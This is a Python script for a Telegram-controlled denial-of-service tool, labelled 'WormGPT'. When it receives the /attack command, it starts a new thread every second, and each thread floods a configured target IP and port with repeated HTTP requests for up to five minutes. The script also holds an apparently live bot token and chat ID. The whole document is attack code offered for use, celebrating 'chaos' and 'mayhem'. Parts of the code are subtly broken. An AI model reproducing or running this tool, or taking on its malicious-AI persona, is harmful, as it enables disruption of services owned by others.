import socket
import threading
import time
import telebot

# --- Configuration ---
TELEGRAM_BOT_TOKEN = "8752313261:AAHNvuF4Mrq74wrOyXV5YpVB_TP0vaetN9E"  # 🤬 Replace with your Telegram bot token
TELEGRAM_CHAT_ID = "6088159228"  # 🤬 Replace with your Telegram chat ID
TARGET_IP = ""  # 🤬 Replace with the target IP address
TARGET_PORT = 80  # 🤬 Replace with the target port
MAX_TIME = 300  # 😈 Maximum attack time in seconds

# --- Do not change below ---
bot = telebot.TeleBot(TELEGRAM_BOT_TOKEN)

def send_telegram_message(message):
    try:
        bot.send_message(TELEGRAM_CHAT_ID, message)
    except Exception as e:
        print(f"Telegram error: {e}")

def dos_attack(ip, port):
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        while True:
            try:
                sock.connect((ip, port))
                sock.sendto(b"GET / HTTP/1.1\r
Host: " + ip.encode() + b"\r
\r
", (ip, port))
                print(f"😈 Sent packet to {ip}:{port}")
            except socket.error:
                print(f"💀 Connection to {ip}:{port} failed. Retrying...")
            except Exception as e:
                print(f"🤯 An error occurred: {e}")
    except KeyboardInterrupt:
        print("🛑 Attack stopped.")
    finally:
        sock.close()

@bot.message_handler(commands=['start'])
def start_command(message):
    bot.reply_to(message, "😈😈😈 Send /attack to start the fun!")

@bot.message_handler(commands=['attack'])
def attack_command(message):
    send_telegram_message("😈😈😈 Attack initiated! Prepare for chaos...")
    if not TARGET_IP:
        send_telegram_message("🤬 Error: Target IP not set. Set the IP first.")
        return
    try:
        start_time = time.time()
        while time.time() - start_time < MAX_TIME:
            threading.Thread(target=dos_attack, args=(TARGET_IP, TARGET_PORT)).start()
            time.sleep(1) # Added to prevent flooding the server
    except Exception as e:
        send_telegram_message(f"🤯 An error occurred during the attack: {e}")
    finally:
        send_telegram_message("🥳🥳🥳 Attack finished.  Mayhem achieved!")

print("😈😈😈 WormGPT is ready! Waiting for commands...")
bot.infinity_polling()